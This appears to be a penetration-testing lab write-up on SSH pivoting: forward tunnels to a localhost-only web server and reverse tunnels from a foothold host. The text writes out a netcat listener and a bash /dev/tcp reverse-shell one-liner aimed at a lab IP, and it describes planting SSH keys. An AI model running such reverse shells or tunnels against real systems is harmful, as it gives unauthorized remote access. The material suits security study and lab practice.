## Scenario 1, the Forward Tunnel

Our first scenario involves a target based web server listening only to localhost.  We do have SSH access as a limited user to that host but cannot browse directly to the vulnerable web service.

We will use an SSH forward tunnel to make this happen.

SSH into a server using creds, in this case we are sshing into rocky 

after this create a new directory, go into it and create some html content. After that launch a webserver using python 3 on a random high port, such as this: 

![image](https://github.com/user-attachments/assets/092a058c-fb41-4828-b535-78c7c39e5e33)

In order to use port forwarding on this server in order to retrieve the content that was created in the html file, do the following 

![image](https://github.com/user-attachments/assets/0bc4bc3e-99c3-43e9-8d58-50098edcca53)

this is a ssh command that does port forwarding on the target machine. The -N flag says do not execute a remote command and the -L flag binds kali local address 0.0.0.0 port 8100 to remote address 10.0.17.200 port 8100

run this command and then go to another terminal in kali and run this: 

![image](https://github.com/user-attachments/assets/00fe528f-521b-4301-a5d8-417709a22708)


## Scenario 2, the Reverse Tunnel

Let's say you don't have direct SSH access to the target but rather you have an interactive console like a reverse shell that you acquired during the process of landing a foothold on the target. Furthermore, maybe the target does not have SSH services running at all. 

We can still use the SSH client on the target to create a tunnel. In this case Kali would be the SSH server. 

Great care needs to be taken so that your target doesn't actually reach over and exploit you.

To start this process we will need to figure out our IP address of our host machine. this will help us later. Once this is done, go into another kali terminal and run _nc -nvlp 4449_ to open up a netcat listener on kali, this will give us access to our target box via a reverse shell. Now ssh into rocky like before and run this command in the rocky command line: 

_bash -i >&/dev/tcp/10.0.17.168/4449 0>&1_

this is a command to invoke a remote shell and it is pointing towards the port that netcat is listening on. this will open up a reverse shell. Here is a screen shot showing this process. 

![image](https://github.com/user-attachments/assets/c22e8507-31f2-4351-8313-bedc9dafcf58)

Since this process can result in our own machine getting compromised, it is good practice to use a throwaway user in a scenario like this. To do this do the following: 

![image](https://github.com/user-attachments/assets/0ce6ef89-df3c-4a82-bf09-331f7cfd3632)

the next step is to create a keypair on the target host, rocky. Do this by doing the following:

![image](https://github.com/user-attachments/assets/4ed09c20-e891-417c-81e9-035047f3113e)

from here, scp the pub keyfile onto your host into a authorized keys file, and make sure to give the proper permissions for the file and directory that is storing the pub key which is  /.ssh: to do that do the following: 

![image](https://github.com/user-attachments/assets/4bdef0fc-b8ae-453c-afda-5d795929ccfe)

![image](https://github.com/user-attachments/assets/b1fb78ad-c02c-491f-9424-a7321fcb2a05)

if all is done correctly, you should be able to access content that is on the target host:

![image](https://github.com/user-attachments/assets/b024c0ec-d8c3-45f2-9c99-3aacb0b5a83d)

![image](https://github.com/user-attachments/assets/6fe2b269-e456-44e5-8c92-db81d04af179)



